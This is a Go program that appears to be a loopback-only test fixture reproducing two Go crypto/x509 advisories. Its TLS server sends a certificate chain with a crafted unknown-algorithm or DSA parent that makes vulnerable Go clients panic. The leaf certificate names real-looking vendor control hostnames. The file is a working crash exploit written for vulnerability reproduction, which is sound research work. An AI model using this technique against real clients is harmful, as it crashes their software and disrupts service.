// Loopback-only TLS fixture for GO-2024-2598 and GO-2025-4013.
//
// The fixture sends one standards-shaped TLS 1.2 server flight with a valid
// leaf followed by two same-subject candidate parents. Depending on -mode, the
// second parent has either an unknown public-key algorithm or a DSA public key.
// Vulnerable Go clients panic in crypto/x509.alreadyInChain before a trusted
// chain is found. The listener is intentionally fixed to IPv4 loopback.
package main

import (
	"bytes"
	"crypto/dsa"
	"crypto/ecdsa"
	"crypto/elliptic"
	"crypto/rand"
	"crypto/tls"
	"crypto/x509"
	"crypto/x509/pkix"
	"encoding/asn1"
	"flag"
	"fmt"
	"math/big"
	"net"
	"os"
	"time"
)

var mode = flag.String("mode", "unknown", "fixture mode: unknown or dsa")

type certificate struct {
	Raw                asn1.RawContent
	TBSCertificate     tbsCertificate
	SignatureAlgorithm pkix.AlgorithmIdentifier
	SignatureValue     asn1.BitString
}

type tbsCertificate struct {
	Raw                asn1.RawContent
	Version            int `asn1:"optional,explicit,default:0,tag:0"`
	SerialNumber       *big.Int
	SignatureAlgorithm pkix.AlgorithmIdentifier
	Issuer             asn1.RawValue
	Validity           validity
	Subject            asn1.RawValue
	PublicKey          publicKeyInfo
	UniqueID           asn1.BitString   `asn1:"optional,tag:1"`
	SubjectUniqueID    asn1.BitString   `asn1:"optional,tag:2"`
	Extensions         []pkix.Extension `asn1:"omitempty,optional,explicit,tag:3"`
}

type validity struct {
	NotBefore, NotAfter time.Time
}

type publicKeyInfo struct {
	Raw       asn1.RawContent
	Algorithm pkix.AlgorithmIdentifier
	PublicKey asn1.BitString
}

var (
	oidPublicKeyDSA             = asn1.ObjectIdentifier{1, 2, 840, 10040, 4, 1}
	oidSignatureDSAWithSHA256   = asn1.ObjectIdentifier{2, 16, 840, 1, 101, 3, 4, 3, 2}
	ecdsaSubjectPublicKeyOIDTLV = []byte{0x06, 0x07, 0x2a, 0x86, 0x48, 0xce, 0x3d, 0x02, 0x01}
)

func makeBaseChain() (leafDER, parentDER []byte, leafKey *ecdsa.PrivateKey, err error) {
	now := time.Now()
	parentKey, err := ecdsa.GenerateKey(elliptic.P256(), rand.Reader)
	if err != nil {
		return nil, nil, nil, err
	}
	parent := &x509.Certificate{
		SerialNumber:          big.NewInt(1),
		Subject:               pkix.Name{CommonName: "X"},
		NotBefore:             now.Add(-time.Hour),
		NotAfter:              now.Add(24 * time.Hour),
		IsCA:                  true,
		KeyUsage:              x509.KeyUsageCertSign | x509.KeyUsageCRLSign,
		BasicConstraintsValid: true,
		SubjectKeyId:          []byte{1, 2, 3},
	}
	parentDER, err = x509.CreateCertificate(rand.Reader, parent, parent, &parentKey.PublicKey, parentKey)
	if err != nil {
		return nil, nil, nil, err
	}
	parsedParent, err := x509.ParseCertificate(parentDER)
	if err != nil {
		return nil, nil, nil, err
	}

	leafKey, err = ecdsa.GenerateKey(elliptic.P256(), rand.Reader)
	if err != nil {
		return nil, nil, nil, err
	}
	leaf := &x509.Certificate{
		SerialNumber:          big.NewInt(2),
		Subject:               pkix.Name{CommonName: "leaf"},
		NotBefore:             now.Add(-time.Hour),
		NotAfter:              now.Add(24 * time.Hour),
		KeyUsage:              x509.KeyUsageDigitalSignature,
		ExtKeyUsage:           []x509.ExtKeyUsage{x509.ExtKeyUsageServerAuth},
		BasicConstraintsValid: true,
		AuthorityKeyId:        []byte{1, 2, 3},
		DNSNames: []string{
			"api.control.verkada.com",
			"relay.control.verkada.com",
			"update.control.verkada.com",
		},
		IPAddresses: []net.IP{net.ParseIP("127.0.0.1")},
	}
	leafDER, err = x509.CreateCertificate(rand.Reader, leaf, parsedParent, &leafKey.PublicKey, parentKey)
	if err != nil {
		return nil, nil, nil, err
	}
	return leafDER, parentDER, leafKey, nil
}

func makeUnknownParent(parentDER []byte) ([]byte, error) {
	if count := bytes.Count(parentDER, ecdsaSubjectPublicKeyOIDTLV); count != 1 {
		return nil, fmt.Errorf("expected one ECDSA SPKI OID, found %d", count)
	}
	unknown := append([]byte(nil), parentDER...)
	replacement := append([]byte(nil), ecdsaSubjectPublicKeyOIDTLV...)
	replacement[len(replacement)-1] = 0x7f
	unknown = bytes.Replace(unknown, ecdsaSubjectPublicKeyOIDTLV, replacement, 1)
	parsed, err := x509.ParseCertificate(unknown)
	if err != nil {
		return nil, err
	}
	if parsed.PublicKeyAlgorithm != x509.UnknownPublicKeyAlgorithm || parsed.PublicKey != nil {
		return nil, fmt.Errorf("unknown-key parent did not parse as nil/unknown")
	}
	return unknown, nil
}

func makeDSAParent() ([]byte, error) {
	var params dsa.Parameters
	if err := dsa.GenerateParameters(&params, rand.Reader, dsa.L1024N160); err != nil {
		return nil, err
	}
	priv := &dsa.PrivateKey{PublicKey: dsa.PublicKey{Parameters: params}}
	if err := dsa.GenerateKey(priv, rand.Reader); err != nil {
		return nil, err
	}

	type dsaParams struct{ P, Q, G *big.Int }
	paramDER, err := asn1.Marshal(dsaParams{priv.P, priv.Q, priv.G})
	if err != nil {
		return nil, err
	}
	yDER, err := asn1.Marshal(priv.Y)
	if err != nil {
		return nil, err
	}
	spki := publicKeyInfo{
		Algorithm: pkix.AlgorithmIdentifier{
			Algorithm:  oidPublicKeyDSA,
			Parameters: asn1.RawValue{FullBytes: paramDER},
		},
		PublicKey: asn1.BitString{Bytes: yDER, BitLength: 8 * len(yDER)},
	}

	rdn := pkix.Name{CommonName: "X"}.ToRDNSequence()
	rawNameBytes, err := asn1.Marshal(rdn)
	if err != nil {
		return nil, err
	}
	rawName := asn1.RawValue{FullBytes: rawNameBytes}
	algorithm := pkix.AlgorithmIdentifier{Algorithm: oidSignatureDSAWithSHA256}
	tbs := tbsCertificate{
		Version:            0,
		SerialNumber:       big.NewInt(3),
		SignatureAlgorithm: algorithm,
		Issuer:             rawName,
		Validity:           validity{NotBefore: time.Now().Add(-time.Hour), NotAfter: time.Now().Add(24 * time.Hour)},
		Subject:            rawName,
		PublicKey:          spki,
	}
	der, err := asn1.Marshal(certificate{
		TBSCertificate:     tbs,
		SignatureAlgorithm: algorithm,
		SignatureValue:     asn1.BitString{Bytes: []byte{0}, BitLength: 8},
	})
	if err != nil {
		return nil, err
	}
	parsed, err := x509.ParseCertificate(der)
	if err != nil {
		return nil, err
	}
	if parsed.PublicKeyAlgorithm != x509.DSA {
		return nil, fmt.Errorf("DSA parent parsed as %v", parsed.PublicKeyAlgorithm)
	}
	return der, nil
}

func main() {
	flag.Parse()
	if *mode != "unknown" && *mode != "dsa" {
		fmt.Fprintln(os.Stderr, "-mode must be unknown or dsa")
		os.Exit(2)
	}

	leafDER, parentDER, leafKey, err := makeBaseChain()
	if err != nil {
		fmt.Fprintln(os.Stderr, err)
		os.Exit(1)
	}
	var badParent []byte
	if *mode == "unknown" {
		badParent, err = makeUnknownParent(parentDER)
	} else {
		badParent, err = makeDSAParent()
	}
	if err != nil {
		fmt.Fprintln(os.Stderr, err)
		os.Exit(1)
	}
	leaf, err := x509.ParseCertificate(leafDER)
	if err != nil {
		fmt.Fprintln(os.Stderr, err)
		os.Exit(1)
	}

	config := &tls.Config{
		Certificates: []tls.Certificate{{
			Certificate: [][]byte{leafDER, parentDER, badParent},
			PrivateKey:  leafKey,
			Leaf:        leaf,
		}},
		MinVersion: tls.VersionTLS12,
		MaxVersion: tls.VersionTLS12,
	}
	listener, err := tls.Listen("tcp4", "127.0.0.1:18444", config)
	if err != nil {
		fmt.Fprintln(os.Stderr, err)
		os.Exit(1)
	}
	defer listener.Close()
	fmt.Printf("BH61_X509_LISTENING mode=%s addr=127.0.0.1:18444 leaf=%d parent=%d adversarial=%d total_cert_bytes=%d\n", *mode, len(leafDER), len(parentDER), len(badParent), len(leafDER)+len(parentDER)+len(badParent))

	conn, err := listener.Accept()
	if err != nil {
		fmt.Fprintln(os.Stderr, err)
		os.Exit(1)
	}
	defer conn.Close()
	_ = conn.SetDeadline(time.Now().Add(20 * time.Second))
	err = conn.(*tls.Conn).Handshake()
	fmt.Printf("BH61_X509_SERVER_RESULT mode=%s err=%v\n", *mode, err)
}
